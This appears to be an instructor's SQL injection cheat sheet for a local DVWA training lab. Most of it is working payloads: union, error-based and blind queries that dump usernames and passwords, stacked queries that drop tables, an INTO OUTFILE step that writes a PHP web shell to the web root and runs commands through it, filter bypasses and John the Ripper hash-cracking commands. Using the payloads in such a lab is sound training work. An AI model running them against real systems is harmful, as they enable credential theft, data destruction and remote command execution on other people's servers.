
/* DVWA SQL Injection Lab
=================================================
Target paths (DVWA locally setup):
- In-band SQLi: vulnerabilities/sqli/?id=1&Submit=Submit
- Blind SQLi:   vulnerabilities/sqli_blind/?id=1&Submit=Submit

Notes:
- Use comment tails: `-- -`, or `-- -`
- Run only in your legal DVWA lab; set Security Level to Low (for most of the demos).
- I have provided "a modified version of DVWA and Guidlines to modify XAMPP configurations" on GCR to practice these.

*/

------------------------------------------------
--1) BASIC BOOLEAN TESTS (IN-BAND)
------------------------------------------------
id='1' AND 1=1-- -
  -- Confirms injectable predicate (TRUE branch returns a normal row/page).

id='1' AND 1=2-- -
  -- Confirms control of logic (FALSE branch returns empty/“not found”).

-- id='
  -- Probes quote handling; if an SQL error appears, input is likely injectable.

----------------------------------------------------
--2) UNION-BASED EXTRACTION
----------------------------------------------------
id='1' ORDER BY 2-- -
  -- Checks column ordering; success suggests at least 2 columns selected.

id='1' ORDER BY 3-- -
  -- Error indicates there are only 2 columns in the SELECT list.

id='1' UNION SELECT 1,2-- -
  -- Locates echo positions by printing controlled constants in result slots.

id='1' UNION SELECT @@version, user(); -- -
  -- Prints DB server version and current DB user to the page.

id='1' UNION SELECT database(), version()-- -
  -- Reveals current database name and server version string.

id='1' UNION SELECT table_name, 2 FROM information_schema.tables WHERE table_schema = database()-- -
  -- Lists all table names in the active database.

id='1' UNION SELECT column_name, 2 FROM information_schema.columns WHERE table_schema = database() AND table_name='users'-- -
  -- Lists column names for the `users` table.

id='1' UNION SELECT user, password FROM users-- -
  -- Dumps username and password columns from table `users`.

id='1' UNION SELECT TO_BASE64(CONCAT(user,':',password)), 2 FROM users-- -
  -- Dumps credentials as base64 to avoid encoding/print issues.

--------------------------------------------------
--3) ERROR-BASED EXTRACTION
--------------------------------------------------
id='1' AND UPDATEXML(1, CONCAT(0x7e,(SELECT database()),0x7e), 1)-- -
  -- Forces an XML error that leaks the current database name in the error text.

id='1' AND EXTRACTVALUE(1, CONCAT(0x7e,(SELECT user()),0x7e))-- -
  -- Triggers error text that includes the current DB user.

id='1' AND UPDATEXML(1, CONCAT(0x7e,(SELECT user FROM users LIMIT 0,1),0x7e), 1)-- -
  -- Leaks the first username via XML function error message.

id='1' AND (SELECT 1 FROM (SELECT COUNT(*), CONCAT((SELECT database()), FLOOR(RAND(0)*2)) x FROM information_schema.tables GROUP BY x) y)-- -
  -- Randomized-duplicate-key trick to surface database name in an error context.

--------------------------------------------------
--4) BOOLEAN-BASED BLIND (INFERENTIAL)
--------------------------------------------------
id='1' AND 1=1-- -
  -- Establishes TRUE response shape (e.g., “User ID exists!”).

id='1' AND 1=2-- -
  -- Establishes FALSE response shape (e.g., “User ID does not exist!”).

id='1' AND LENGTH(database())>5-- -
  -- Infers database name length threshold via content change.

id='1' AND SUBSTRING(database(),1,1)='d'-- -
  -- Guesses first character of database name using equality test.

id='1' AND ASCII(SUBSTRING(database(),1,1))>109-- -
  -- Binary-searches first character’s ASCII value (fewer requests).

id='1' AND (SELECT COUNT(*) FROM information_schema.tables WHERE table_schema=database())>5-- -
  -- Infers table count threshold in current database.

id='1' AND SUBSTRING((SELECT table_name FROM information_schema.tables WHERE table_schema=database() LIMIT 0,1),1,1)='u'-- -
  -- Extracts the first character of the first table’s name.

--------------------------------------------------
--5) TIME-BASED BLIND (INFERENTIAL)
--------------------------------------------------
id='1' AND SLEEP(5)-- -
  -- Confirms ability to delay server response (timing side-channel).

id='1' AND IF(SUBSTRING(database(),1,1)='d', SLEEP(5), 0)-- -
  -- Delays only if the first DB-name character equals 'd' (TRUE branch).

id='1' AND IF(ASCII(SUBSTRING((SELECT user()),1,1))>77, SLEEP(5), 0)-- -
  -- Binary-searches the first character of current user via conditional delay.

id='1' AND IF((SELECT COUNT(*) FROM information_schema.tables WHERE table_schema=database())>5, SLEEP(5), 0)-- -
  -- Times the page only when table count exceeds a threshold.

--------------------------------------------------
--6) STACKED QUERIES (LIKELY DISABLED IN DVWA): Demonstration only; DVWA’s default mysqli config usually blocks multi-statements.
--------------------------------------------------

id='1'; SELECT 'STACKED_OK' AS msg;-- -


id='1'; SELECT SLEEP(5)-- -
  
  
id='1'; DROP TABLE access_log;-- -                        #foreign key here (how to figure out forign key constraint is your task)
id='1'; DROP TABLE security_log;-- -                      #foreign key here  
id='1'; DROP TABLE users;-- -
--------------------------------------------------
--7) SECOND-ORDER SQL INJECTION (REFERENCE)
--------------------------------------------------
-- DVWA does not include a canonical second-order SQLi lab by default. Use provided modified version and guidelines.
http://127.0.0.1/DVWA/vulnerabilities/sqli_secondorder/  --To see the Guest Comments (The page actually executing Second order injection) 
http://127.0.0.1/dvwa/vulnerabilities/xss_s/             --To add second order injection 


8) Out of Band 

1' UNION SELECT CONCAT('db=',database(),' user=',user()), 'x' INTO OUTFILE '/opt/lampp/htdocs/dvwa_oob.txt'-- -                     //change the path according to you
then read the written file http://localhost/dvwax_oob.txt

1' UNION SELECT "<?php system($_GET['c']); ?>", 'x' INTO OUTFILE '/opt/lampp/htdocs/s.php'-- -
then http://127.0.0.1/s.php?c=<PROCESS_NAME>                                                                                    http://127.0.0.1/s.php?c=ls


--------------------------------------------------
9) FILTER BYPASSES (MEDIUM/HIGH IDEAS)
--------------------------------------------------
1 AND 1=1
  -- Numeric-only predicate if quotes are filtered/escaped.

1/**/UNION/**/SELECT/**/1,2-- -
  -- Uses inline comments to evade naive keyword/space filters.

1' UnIoN SeLeCt 1,2-- -
  -- Case-flipped keywords to bypass case-sensitive filters.

1 AND 1--1=0
  -- Logical equivalence proof to avoid AND/OR keywords.



--------------------------------------------------
Extras
--------------------------------------------------

john --format=raw-md5 --incremental=ASCII abc.txt  -- -abc.txt containing hash
john --show --format=raw-md5
rm ~/.john/john.pot




